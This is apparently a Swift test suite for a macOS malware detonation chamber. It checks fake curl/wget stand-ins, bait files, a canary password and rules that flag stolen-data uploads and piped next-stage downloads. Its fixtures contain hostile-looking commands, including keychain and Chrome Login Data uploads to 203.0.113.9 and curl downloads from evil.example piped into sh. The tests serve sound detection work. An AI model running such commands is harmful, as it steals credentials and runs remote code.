import Foundation
import Testing

@testable import MacxCore

@Suite("Detonation chamber phase 2: fake internet and sleeps")
struct ChamberNetTests {
    let judge = ChamberJudge(guestHome: URL(fileURLWithPath: ChamberImage.guestHome))
    let home = ChamberImage.guestHome

    @Test func readsTheStandInsRequestLog() {
        // tool, method, url, output, what the body carried, then the files it would send.
        let log = [
            "curl\tGET\thttps://evil.example/stage2.sh\t/tmp/s2.sh\t",
            "curl\tPOST\thttps://203.0.113.9/up\t\tbait,canary\t\(home)/Library/Keychains/login.keychain-db\tnotes.zip",
            "wget\t\thttp://evil.example/x\t-\t",
            "curl\tGET\tfile:///etc/passwd\t\t",  // not http(s)
            "nc\tGET\thttps://x\t\t",  // not a stand-in
            "junk",
        ].joined(separator: "\n")
        let r = ChamberRequest.parse(log)
        #expect(r.count == 3)
        #expect(r[0] == ChamberRequest(tool: "curl", method: "GET", url: "https://evil.example/stage2.sh", output: "/tmp/s2.sh"))
        #expect(r[1].uploads == ["\(home)/Library/Keychains/login.keychain-db", "notes.zip"])
        #expect(r[1].carries == ["bait", "canary"])
        #expect(r[2].method == "GET")
        #expect(r[2].output == nil)  // "-" is the screen
    }

    @Test func uploadingACopyOfBaitOrThePasswordIsCritical() {
        let copy = ChamberRequest(tool: "curl", method: "POST", url: "https://x/u", uploads: ["/tmp/out.zip"], carries: ["bait"])
        let a = judge.networkAndSleepRules(requests: [copy], sleeps: [])
        #expect(a.map(\.rule) == ["uploads-stolen-data"])
        #expect(a.first?.title.contains("copy") == true)
        #expect(a.first?.detail?.contains("/tmp/out.zip") == true)
        let typed = ChamberRequest(tool: "curl", method: "POST", url: "https://x/u", carries: ["canary"])
        #expect(judge.networkAndSleepRules(requests: [typed], sleeps: []).map(\.severity) == [.critical])
    }

    @Test func everyBaitFileCarriesTheMarker() {
        #expect(!ChamberImage.bait.isEmpty)
        for (path, body) in ChamberImage.bait {
            #expect(body.contains(ChamberImage.baitMarker), "\(path)")
            #expect(ChamberJudge.isBait("/" + path, home: home), "\(path)")
        }
        for path in ChamberImage.decoys.keys { #expect(!ChamberJudge.isBait("/" + path, home: home), "\(path)") }
    }

    @Test func uploadingBaitIsCritical() {
        let up = ChamberRequest(
            tool: "curl", method: "POST", url: "https://203.0.113.9/up", uploads: ["\(home)/Library/Keychains/login.keychain-db"])
        let a = judge.networkAndSleepRules(requests: [up], sleeps: [])
        #expect(a.contains { $0.rule == "uploads-stolen-data" && $0.severity == .critical && $0.detail?.contains("203.0.113.9") == true })
        let chrome = ChamberRequest(
            tool: "curl", method: "POST", url: "https://x/u",
            uploads: ["\(home)/Library/Application Support/Google/Chrome/Default/Login Data"])
        #expect(judge.networkAndSleepRules(requests: [chrome], sleeps: []).map(\.rule) == ["uploads-stolen-data"])
    }

    @Test func sendingTheCanaryPasswordIsCritical() {
        let r = ChamberRequest(tool: "curl", method: "GET", url: "https://x/c?p=\(ChamberImage.canaryPassword)")
        #expect(judge.networkAndSleepRules(requests: [r], sleeps: []).contains { $0.rule == "uploads-stolen-data" })
    }

    @Test func ordinaryUploadsAndDownloadsAreNotStealing() {
        let r = [
            ChamberRequest(tool: "curl", method: "POST", url: "https://x/u", uploads: ["\(home)/Documents/notes.txt"]),
            ChamberRequest(tool: "curl", method: "GET", url: "https://x/a.sh"),
        ]
        #expect(judge.networkAndSleepRules(requests: r, sleeps: []).isEmpty)
    }

    @Test func sleepsAreReadTheWaySleepReadsThem() {
        #expect(ChamberSleeps.parse("600\n1.5\nnope\n-3\n") == [600, 1.5])
        // One line per call; suffixes and several numbers add up, as in busybox's and macOS's sleep.
        #expect(ChamberSleeps.parse("1m\n0.5h\n1d\n2 3s\n") == [60, 1800, 86400, 5])
        #expect(ChamberSleeps.parse("infinity\n") == [.infinity])
        #expect(ChamberSleeps.parse(String(repeating: "1\n", count: 20_000)).count == 10_000)
    }

    @Test func longWaitsAreFlagged() {
        #expect(judge.networkAndSleepRules(requests: [], sleeps: [30, 40]).map(\.rule) == ["waits-before-acting"])
        #expect(judge.networkAndSleepRules(requests: [], sleeps: [1, 2, 5]).isEmpty)
        #expect(judge.networkAndSleepRules(requests: [], sleeps: [600]).first?.title.contains("10 min") == true)
        #expect(judge.networkAndSleepRules(requests: [], sleeps: [.infinity]).first?.title.contains("forever") == true)
    }

    @Test func theVerdictCountsWaitsAndRequests() {
        let r = judge.judge(events: [], samplePID: 500, requests: [], sleeps: [900])
        #expect(r.verdict == .caution)
        #expect(r.alerts.map(\.rule) == ["waits-before-acting"])
        let up = ChamberRequest(
            tool: "curl", method: "POST", url: "https://203.0.113.9/up", uploads: ["\(home)/Library/Keychains/login.keychain-db"])
        #expect(judge.judge(events: [], samplePID: 500, requests: [up], sleeps: []).verdict == .dangerous)
    }

    @Test func sleepStandInWritesDownTheWaitAndReturnsAtOnce() throws {
        let tmp = try TempDir()
        let started = Date()
        #expect(try StandIn.run("sleep", ["600"], records: tmp.url).status == 0)
        #expect(try StandIn.run("sleep", ["1", "2m"], records: tmp.url).status == 0)
        #expect(Date().timeIntervalSince(started) < 10)
        #expect(try tmp.read("records/sleeps") == "600\n1 2m\n")
    }

    @Test func followKeepsToItsLimits() {
        var answers = ChamberAnswers()
        let requests =
            (0..<15).map { ChamberRequest(tool: "curl", method: "GET", url: "https://x/\($0)") } + [
                ChamberRequest(tool: "curl", method: "POST", url: "https://x/up")
            ]
        let first = answers.toFetch(from: requests)
        #expect(first.count == ChamberAnswers.maxURLs)
        #expect(!first.contains("https://x/up"))  // uploads are never fetched
        for u in first {
            let kept = answers.add(url: u, body: Data("echo hi".utf8))
            #expect(kept)
        }
        #expect(answers.toFetch(from: requests).isEmpty)
        let extra = answers.add(url: "https://x/extra", body: Data())
        #expect(!extra)
        var big = ChamberAnswers()
        let tooBig = big.add(url: "https://x/big", body: Data(count: ChamberAnswers.maxBytesPerURL + 1))
        #expect(!tooBig)
        let files = answers.guestFiles()
        #expect(files.first?.name == "index")
        #expect(files.count == ChamberAnswers.maxURLs + 1)
        #expect(String(decoding: files[0].data, as: UTF8.self).hasPrefix("1\thttps://x/0\n"))
    }
}

@Suite("Detonation chamber phase 2: downloads that run")
struct ChamberNextStageTests {
    let judge = ChamberJudge(guestHome: URL(fileURLWithPath: ChamberImage.guestHome))

    /// strace lines for the sample (pid 365) starting children: (pid, seconds after start, execve path, argv).
    func events(_ execs: [(Int, Double, String, [String])]) -> [ESEvent] {
        var lines = [#"365 1795494743.000000 execve("/bin/sh", ["/bin/sh", "./sample.sh"], 0x1 /* 1 var */) = 0"#]
        for (pid, t, path, argv) in execs {
            let time = String(format: "%.6f", 1_795_494_743 + t)
            let list = argv.map { "\"\($0)\"" }.joined(separator: ", ")
            lines.append("365 \(time) clone(child_stack=NULL, flags=SIGCHLD) = \(pid)")
            lines.append(#"\#(pid) \#(time) execve("\#(path)", [\#(list)], 0x1 /* 1 var */) = 0"#)
        }
        return StraceLog.parse(lines.joined(separator: "\n")).events
    }

    func rules(_ e: [ESEvent], _ requests: [ChamberRequest] = []) -> [String] {
        judge.judge(events: e, samplePID: 365, requests: requests).alerts.map(\.rule)
    }

    @Test func aDownloadPipedIntoAShellIsTheNextStage() {
        let e = events([
            (366, 0.1, "/usr/bin/curl", ["curl", "-fsSL", "https://x/s2.sh"]), (367, 0.1, "/bin/sh", ["sh"]),
        ])
        #expect(rules(e).contains("downloads-next-stage"))
        // python3 reading the download from stdin too, and bash -s.
        #expect(
            rules(events([(366, 0.1, "/usr/bin/curl", ["curl", "https://x/a"]), (367, 0.2, "/usr/bin/python3", ["python3"])])).contains(
                "downloads-next-stage"))
        #expect(
            rules(
                events([(366, 0.1, "/usr/bin/wget", ["wget", "-qO-", "https://x/a"]), (367, 0.2, "/bin/bash", ["bash", "-s", "--", "x"])])
            ).contains("downloads-next-stage"))
    }

    @Test func aSavedDownloadThatRunsIsTheNextStage() {
        let saved = [ChamberRequest(tool: "curl", method: "GET", url: "https://x/s2", output: "/Users/chamber/Downloads/s2")]
        // Run by path, relative to where it was saved, or handed to an interpreter.
        #expect(rules(events([(366, 1, "./s2", ["./s2"])]), saved).contains("downloads-next-stage"))
        #expect(rules(events([(366, 1, "/Users/chamber/Downloads/s2", ["s2"])]), saved).contains("downloads-next-stage"))
        #expect(rules(events([(366, 1, "/bin/bash", ["bash", "s2"])]), saved).contains("downloads-next-stage"))
        // `sh -c "$(curl …)"` with nothing answered runs an empty command right after the download.
        let e = events([(366, 0.1, "/usr/bin/curl", ["curl", "-fsSL", "https://x/s2.sh"]), (367, 0.3, "/bin/sh", ["sh", "-c", ""])])
        #expect(rules(e).contains("downloads-next-stage"))
    }

    @Test func downloadsThatAreOnlyKeptAreNot() {
        let saved = [ChamberRequest(tool: "curl", method: "GET", url: "https://x/a.tgz", output: "/Users/chamber/Downloads/a.tgz")]
        let e = events([
            (366, 0.1, "/usr/bin/curl", ["curl", "-o", "a.tgz", "https://x/a.tgz"]), (367, 0.2, "/bin/tar", ["tar", "xzf", "a.tgz"]),
            (368, 5, "/bin/sh", ["sh", "./other.sh"]), (369, 5, "/bin/sh", ["sh", "-c", "echo done"]),
        ])
        #expect(!rules(e, saved).contains("downloads-next-stage"))
        // A shell started long after the download isn't fed by it.
        let late = events([(366, 0.1, "/usr/bin/curl", ["curl", "https://x/a"]), (367, 30, "/bin/sh", ["sh"])])
        #expect(!rules(late).contains("downloads-next-stage"))
    }
}

@Suite("Detonation chamber phase 2: the fake internet's stand-ins")
struct ChamberNetStandInTests {
    func requests(_ tmp: TempDir) throws -> [ChamberRequest] {
        ChamberRequest.parse((try? tmp.read("records/requests")) ?? "")
    }

    @Test func curlWritesDownTheRequestAndAnswersNothing() throws {
        let tmp = try TempDir()
        let r = try StandIn.run("curl", ["-fsSL", "https://example.invalid/stage2.sh"], records: tmp.url)
        #expect(r.status == 0)
        #expect(r.out.isEmpty)
        #expect(try requests(tmp) == [ChamberRequest(tool: "curl", method: "GET", url: "https://example.invalid/stage2.sh")])
        // No scheme: curl means http.
        _ = try StandIn.run("curl", ["-s", "example.invalid/x"], records: tmp.url)
        #expect(try requests(tmp).last?.url == "http://example.invalid/x")
    }

    @Test func bakedAnswersComeBackForTheirURL() throws {
        let tmp = try TempDir()
        _ = try tmp.file("answers/index", "1\thttps://example.invalid/stage2.sh\n2\thttps://example.invalid/other\n")
        _ = try tmp.file("answers/1", "echo stage two\n")
        let r = try StandIn.run("curl", ["-fsSL", "https://example.invalid/stage2.sh"], records: tmp.url)
        #expect(r.out == "echo stage two\n")
        let w = try StandIn.run("wget", ["-qO-", "https://example.invalid/stage2.sh"], records: tmp.url)
        #expect(w.out == "echo stage two\n")
        #expect(try StandIn.run("curl", ["https://example.invalid/nope"], records: tmp.url).out.isEmpty)
    }

    @Test func savedDownloadsLandWhereTheScriptAsked() throws {
        let tmp = try TempDir()
        let work = tmp.url.appendingPathComponent("work")
        try FileManager.default.createDirectory(at: work, withIntermediateDirectories: true)
        _ = try tmp.file("answers/index", "1\thttps://example.invalid/a\n")
        _ = try tmp.file("answers/1", "payload")
        _ = try StandIn.run("curl", ["-sLo", "out.sh", "https://example.invalid/a"], records: tmp.url, cwd: work)
        #expect(try tmp.read("work/out.sh") == "payload")
        _ = try StandIn.run("curl", ["-sSfLO", "https://example.invalid/dir/tool.sh?x=1"], records: tmp.url, cwd: work)
        #expect(tmp.exists("work/tool.sh"))  // empty answer, but the file exists like a real download
        _ = try StandIn.run("wget", ["-q", "https://example.invalid/path/file.bin"], records: tmp.url, cwd: work)
        #expect(tmp.exists("work/file.bin"))
        _ = try StandIn.run("nscurl", ["-o", "n.out", "https://example.invalid/a"], records: tmp.url, cwd: work)
        #expect(try tmp.read("work/n.out") == "payload")
        let outs = try requests(tmp).map { $0.output ?? "" }
        #expect(outs.count == 4)
        for (out, name) in zip(outs, ["out.sh", "tool.sh", "file.bin", "n.out"]) { #expect(out.hasSuffix("/work/\(name)"), "\(out)") }
    }

    @Test func filesItWouldSendAreResolved() throws {
        let tmp = try TempDir()
        let work = tmp.url.appendingPathComponent("work")
        for f in ["data.txt", "notes.txt", "blob.bin", "up.txt"] { _ = try tmp.file("work/\(f)", "plain") }
        _ = try StandIn.run(
            "curl",
            [
                "-X", "POST", "-F", "file=@data.txt;type=text/plain", "-F", "x=<notes.txt", "--data-binary", "@blob.bin", "-T", "up.txt",
                "-d", "@-",
                "https://example.invalid/up",
            ],
            records: tmp.url, cwd: work, stdin: "from stdin")
        let r = try #require(try requests(tmp).first)
        #expect(r.method == "POST")
        #expect(r.uploads.map { ($0 as NSString).lastPathComponent } == ["data.txt", "notes.txt", "blob.bin", "up.txt", "(stdin)"])
        #expect(r.uploads.dropLast().allSatisfy { $0.hasPrefix("/") })
        #expect(r.carries.isEmpty)
        // Plain data makes it a POST; an upload alone a PUT; -G keeps it a GET.
        _ = try StandIn.run("curl", ["-d", "a=1", "https://example.invalid/p"], records: tmp.url, cwd: work)
        _ = try StandIn.run("curl", ["-T", "up.txt", "https://example.invalid/t"], records: tmp.url, cwd: work)
        _ = try StandIn.run("curl", ["-G", "-d", "q=1", "https://example.invalid/g"], records: tmp.url, cwd: work)
        _ = try StandIn.run("wget", ["--post-file=data.txt", "https://example.invalid/w"], records: tmp.url, cwd: work)
        _ = try StandIn.run("nscurl", ["-T", "data.txt", "https://example.invalid/n"], records: tmp.url, cwd: work)
        let all = try requests(tmp)
        #expect(all.dropFirst().map(\.method) == ["POST", "PUT", "GET", "POST", "PUT"])
        #expect(all.last?.uploads.first?.hasSuffix("/work/data.txt") == true)
    }

    @Test func whatTheBodyCarriesIsMarked() throws {
        let tmp = try TempDir()
        let work = tmp.url.appendingPathComponent("work")
        _ = try tmp.file("work/copy.tar", "header \(ChamberImage.baitMarker) keychain\n")
        _ = try tmp.file("work/pw.txt", "\(ChamberImage.canaryPassword)\n")
        _ = try StandIn.run("curl", ["-F", "f=@copy.tar", "https://example.invalid/a"], records: tmp.url, cwd: work)
        _ = try StandIn.run("curl", ["--data-urlencode", "p@pw.txt", "https://example.invalid/b"], records: tmp.url, cwd: work)
        _ = try StandIn.run(
            "curl", ["-H", "X-P: \(ChamberImage.canaryPassword)", "https://example.invalid/c"], records: tmp.url, cwd: work)
        _ = try StandIn.run(
            "wget", ["--post-data=p=\(ChamberImage.canaryPassword)", "https://example.invalid/d"], records: tmp.url, cwd: work)
        _ = try StandIn.run("curl", ["-d", "nothing", "https://example.invalid/e"], records: tmp.url, cwd: work)
        #expect(try requests(tmp).map(\.carries) == [["bait"], ["canary"], ["canary"], ["canary"], []])
    }

    @Test func archiveStandInsKeepTheBaitRecognisable() throws {
        let tmp = try TempDir()
        let work = tmp.url.appendingPathComponent("work")
        _ = try tmp.file("work/loot/k.txt", "x \(ChamberImage.baitMarker) y")
        _ = try StandIn.run("ditto", ["-c", "-k", "--sequesterRsrc", "--keepParent", "loot", "out.zip"], records: tmp.url, cwd: work)
        _ = try StandIn.run("zip", ["-qr", "two", "loot"], records: tmp.url, cwd: work)
        for f in ["work/out.zip", "work/two.zip"] {
            let d = try Data(contentsOf: tmp.url.appendingPathComponent(f))
            #expect(d.range(of: Data(ChamberImage.baitMarker.utf8)) != nil, "\(f)")
        }
        _ = try StandIn.run("ditto", ["loot", "copy"], records: tmp.url, cwd: work)
        #expect(tmp.exists("work/copy/k.txt"))
    }

    @Test func headAndStatusCodesAnswerLikeAServer() throws {
        let tmp = try TempDir()
        #expect(try StandIn.run("curl", ["-sI", "https://example.invalid/"], records: tmp.url).out.hasPrefix("HTTP/1.1 200 OK"))
        #expect(
            try StandIn.run("curl", ["-s", "-o", "/dev/null", "-w", "%{http_code}", "https://example.invalid/"], records: tmp.url).out
                == "200")
        #expect(try requests(tmp).map(\.method) == ["HEAD", "GET"])
    }
}

/// Serves fixed bodies by URL, like a web server, and counts requests.
final class FakeStageFetcher: ScriptFetching, @unchecked Sendable {
    var bodies: [String: Data] = [:]
    var redirects: [String: String] = [:]
    var requested: [String] = []
    func fetch(_ url: URL) throws -> FetchResult {
        requested.append(url.absoluteString)
        guard let body = bodies[url.absoluteString] else { throw FetchError.status(404) }
        guard body.count <= ChamberAnswers.maxBytesPerURL else { throw FetchError.tooBig(ChamberAnswers.maxBytesPerURL) }
        return FetchResult(finalURL: URL(string: redirects[url.absoluteString] ?? url.absoluteString)!, status: 200, data: body)
    }
}

struct FakeFeed: HashLookup {
    var known: [String: String]
    func lookup(sha256: String) throws -> String? { known[sha256] }
}

@Suite("Detonation chamber phase 2: --follow")
struct ChamberFollowTests {
    func follow(_ f: FakeStageFetcher, feed: HashLookup? = nil, check: (@Sendable (URL) -> FileReport?)? = nil) -> ChamberFollow {
        ChamberFollow(fetcher: f, feed: feed, check: check ?? { _ in nil }, resolve: { _ in ["203.0.113.9"] })
    }

    @Test func localAndPrivateAddressesAreNeverFetched() {
        for host in [
            "localhost", "x.localhost", "printer.local", "router", "127.0.0.1", "10.1.2.3", "172.20.0.1", "192.168.1.1", "169.254.1.1",
            "100.100.1.1", "0.0.0.0", "::1", "fe80::1", "fd12::1", "::ffff:192.168.1.1", "2130706433", "0x7f.0.0.1", "017700000001",
        ] {
            #expect(ChamberFollow.isPrivate(host: host), "\(host)")
        }
        for host in ["example.com", "203.0.113.9", "8.8.8.8", "raw.githubusercontent.com", "2001:db8::1"] {
            #expect(!ChamberFollow.isPrivate(host: host), "\(host)")
        }
    }

    @Test func fetchesReadOnlyAndRecordsWhatCameBack() {
        let f = FakeStageFetcher()
        let stage2 = Data("echo stage two\n".utf8)
        f.bodies["https://evil.example/s2.sh"] = stage2
        f.redirects["https://evil.example/s2.sh"] = "https://cdn.evil.example/real.sh"
        f.bodies["https://evil.example/bad"] = Data("malware bytes".utf8)
        let feed = FakeFeed(known: [sha256(Data("malware bytes".utf8)): "AMOS"])
        var answers = ChamberAnswers()
        let got = follow(f, feed: feed).fetch(
            ["https://evil.example/s2.sh", "https://evil.example/bad", "https://evil.example/404", "http://192.168.1.1/admin"],
            into: &answers)
        #expect(
            got.map(\.url) == [
                "https://evil.example/s2.sh", "https://evil.example/bad", "https://evil.example/404", "http://192.168.1.1/admin",
            ])
        #expect(got[0].finalURL == "https://cdn.evil.example/real.sh")
        #expect(got[0].bytes == stage2.count)
        #expect(got[0].sha256 == sha256(stage2))
        #expect(got[1].knownMalware == "AMOS")
        #expect(got[2].error != nil)
        #expect(got[3].error?.contains("private") == true)
        // The private address was never contacted; everything tried is settled, so it isn't asked for again.
        #expect(!f.requested.contains { $0.contains("192.168") })
        #expect(answers.bodies["https://evil.example/s2.sh"] == stage2)
        #expect(answers.toFetch(from: got.map { ChamberRequest(tool: "curl", method: "GET", url: $0.url) }).isEmpty)
    }

    @Test func aRedirectIntoTheLocalNetworkIsDropped() {
        let f = FakeStageFetcher()
        f.bodies["https://evil.example/x"] = Data("router page".utf8)
        f.redirects["https://evil.example/x"] = "http://192.168.1.1/"
        var answers = ChamberAnswers()
        let got = follow(f).fetch(["https://evil.example/x"], into: &answers)
        #expect(got[0].error?.contains("private") == true)
        #expect(answers.bodies["https://evil.example/x"] == Data())
    }

    @Test func aNameThatResolvesToTheLocalNetworkIsNotFetched() {
        let f = FakeStageFetcher()
        f.bodies["https://rebind.example/x"] = Data("x".utf8)
        var answers = ChamberAnswers()
        let fw = ChamberFollow(fetcher: f, feed: nil, check: { _ in nil }, resolve: { _ in ["10.0.0.5"] })
        #expect(fw.fetch(["https://rebind.example/x"], into: &answers).first?.error?.contains("private") == true)
        #expect(f.requested.isEmpty)
    }

    @Test func fetchedFilesGetTheFileCheck() {
        let f = FakeStageFetcher()
        f.bodies["https://evil.example/tool"] = Data("#!/bin/sh\necho\n".utf8)
        let seen = Box()
        let check: @Sendable (URL) -> FileReport? = { url in
            seen.names.append(url.lastPathComponent)
            #expect(FileManager.default.isReadableFile(atPath: url.path))
            var r = FileReport(path: url, kind: .script)
            r.findings = [CheckFinding(rule: "download-to-shell", severity: .critical, title: "Downloads code and runs it")]
            return r
        }
        var answers = ChamberAnswers()
        let got = follow(f, check: check).fetch(["https://evil.example/tool"], into: &answers)
        #expect(seen.names == ["tool"])
        #expect(got[0].checkVerdict == .dangerous)
        #expect(got[0].checkSummary?.contains("Downloads code") == true)
        #expect(ChamberFollow.alerts(for: got).map(\.rule) == ["downloads-flagged-file"])
    }

    @Test func roundsStopAtTheLimitsAndMergeWhatEachRoundSaw() throws {
        let f = FakeStageFetcher()
        for i in 0..<4 { f.bodies["https://evil.example/\(i)"] = Data("stage \(i)".utf8) }
        let feed = FakeFeed(known: [sha256(Data("stage 1".utf8)): "AMOS"])
        var seenAnswers: [[String]] = []
        let result = ChamberRounds.run(follow: follow(f, feed: feed)) { answers, round in
            seenAnswers.append(answers.bodies.keys.sorted())
            // Each round asks for the next stage, and does something different.
            let alert = WatchAlert(
                rule: "round-\(round)", severity: .medium, title: "round \(round)", detail: nil, pid: nil, processPath: nil)
            return ChamberRound(
                report: ChamberJudge.conclude(alerts: [alert], skipped: 0, truncated: false),
                requests: [ChamberRequest(tool: "curl", method: "GET", url: "https://evil.example/\(round - 1)")], output: "", seconds: 1)
        }
        #expect(result.rounds.count == ChamberAnswers.maxRounds)
        #expect(seenAnswers == [[], ["https://evil.example/0"], ["https://evil.example/0", "https://evil.example/1"]])
        #expect(result.fetched.map(\.url) == ["https://evil.example/0", "https://evil.example/1"])
        let rules = Set(result.report.alerts.map(\.rule))
        #expect(rules.isSuperset(of: ["round-1", "round-2", "round-3", "downloads-known-malware"]))
        #expect(result.report.verdict == .dangerous)
    }

    @Test func withoutFollowNothingIsFetched() throws {
        var calls = 0
        let result = ChamberRounds.run(follow: nil) { _, _ in
            calls += 1
            return ChamberRound(
                report: ChamberJudge.conclude(alerts: [], skipped: 0, truncated: false),
                requests: [ChamberRequest(tool: "curl", method: "GET", url: "https://evil.example/0")], output: "", seconds: 1)
        }
        #expect(calls == 1)
        #expect(result.fetched.isEmpty)
    }

    @Test func aRoundWithNothingNewToFetchIsTheLast() throws {
        let f = FakeStageFetcher()
        var calls = 0
        _ = ChamberRounds.run(follow: follow(f)) { _, _ in
            calls += 1
            return ChamberRound(
                report: ChamberJudge.conclude(alerts: [], skipped: 0, truncated: false), requests: [], output: "", seconds: 1)
        }
        #expect(calls == 1)
        #expect(f.requested.isEmpty)
    }
}

final class Box: @unchecked Sendable {
    var names: [String] = []
}

@Suite("Detonation chamber phase 2: installer packages")
struct ChamberPackageTests {
    @Test func findsFlatAndComponentScripts() throws {
        let tmp = try TempDir()
        let fm = FileManager.default
        for dir in ["Scripts", "Tool.pkg/Scripts", "Other.pkg"] {
            try fm.createDirectory(at: tmp.url.appendingPathComponent(dir), withIntermediateDirectories: true)
        }
        for f in ["Scripts/postinstall", "Tool.pkg/Scripts/preinstall", "Tool.pkg/Scripts/postinstall", "Tool.pkg/Scripts/helper"] {
            try Data("#!/bin/sh\n".utf8).write(to: tmp.url.appendingPathComponent(f))
        }
        let s = ChamberPackage.scripts(inExpanded: tmp.url)
        #expect(s.map { "\($0.component)/\($0.phase.rawValue)" } == ["/postinstall", "Tool.pkg/preinstall", "Tool.pkg/postinstall"])
        #expect(PackageScript.arguments(packageName: "Setup.pkg") == ["/tmp/Setup.pkg", "/Applications", "/"])
    }

    @Test func notBuiltYetSaysWhereThePlanIs() {
        #expect(ChamberPhase2Error.notBuiltYet("--follow").description.contains("PHASE2.md"))
    }
}

@Suite("One chamber run for the command line and the app")
struct ChamberSessionTests {
    @Test func refusesUntilTheChamberIsSetUp() throws {
        let tmp = try TempDir()
        let script = tmp.url.appendingPathComponent("x.sh")
        try Data("#!/bin/sh\necho hi\n".utf8).write(to: script)
        #expect(throws: ChamberSession.Problem.notSetUp) {
            try ChamberSession.run(script, store: ChamberStore(root: tmp.url.appendingPathComponent("none")), feed: nil)
        }
        #expect(ChamberSession.Problem.notSetUp.description.contains("macx chamber setup"))
    }

    @Test func takesShellScriptsButNotProgramsOrCompiledAppleScript() throws {
        let tmp = try TempDir()
        let sh = tmp.url.appendingPathComponent("a.sh")
        try Data("#!/bin/bash\necho hi\n".utf8).write(to: sh)
        #expect(ChamberSession.canRun(sh))
        #expect(!ChamberSession.canRun(URL(fileURLWithPath: "/bin/ls")))
        let scpt = tmp.url.appendingPathComponent("a.scpt")
        try Data("FasdUAS 1.101.10".utf8).write(to: scpt)
        #expect(!ChamberSession.canRun(scpt))
        #expect(!ChamberSession.canRun(tmp.url.appendingPathComponent("missing.sh")))
    }
}

@Suite("Chamber stages for the status bar")
struct ChamberStageTests {
    @Test func everyStageSaysWhatsHappening() {
        let stages: [ChamberSession.Stage] = [
            .preparing, .building, .booting, .running(limit: 60), .judging, .fetching(count: 2), .rerunning(round: 2),
        ]
        #expect(Set(stages.map(\.label)).count == stages.count)
        #expect(ChamberSession.Stage.running(limit: 60).label.contains("60 s"))
    }
}

/// Runs a chamber stand-in on this Mac with dash (close to the guest's busybox sh), with its records and answers
/// folders moved into a temp folder. Only harmless arguments are used: the live watch reads every command line.
enum StandIn {
    struct Result {
        var out: String
        var status: Int32
    }

    static func run(_ name: String, _ args: [String], records root: URL, cwd: URL? = nil, stdin: String? = nil) throws -> Result {
        let fm = FileManager.default
        guard let text = ChamberImage.standIns[name] else { throw CocoaError(.fileNoSuchFile) }
        let script = text.replacingOccurrences(of: ChamberImage.recordsDir, with: root.appendingPathComponent("records").path)
            .replacingOccurrences(of: ChamberImage.answersDir, with: root.appendingPathComponent("answers").path)
        let bin = root.appendingPathComponent("bin")
        try fm.createDirectory(at: bin, withIntermediateDirectories: true)
        try fm.createDirectory(at: root.appendingPathComponent("records"), withIntermediateDirectories: true)
        let path = bin.appendingPathComponent(name)
        try Data(script.utf8).write(to: path)
        let p = Process()
        p.executableURL = URL(fileURLWithPath: fm.fileExists(atPath: "/bin/dash") ? "/bin/dash" : "/bin/sh")
        p.arguments = [path.path] + args
        p.currentDirectoryURL = cwd ?? root
        let out = Pipe()
        p.standardOutput = out
        p.standardError = FileHandle.nullDevice
        let input = Pipe()
        p.standardInput = input
        try p.run()
        if let stdin { input.fileHandleForWriting.write(Data(stdin.utf8)) }
        try input.fileHandleForWriting.close()
        let data = out.fileHandleForReading.readDataToEndOfFile()
        p.waitUntilExit()
        return Result(out: String(decoding: data, as: UTF8.self), status: p.terminationStatus)
    }
}
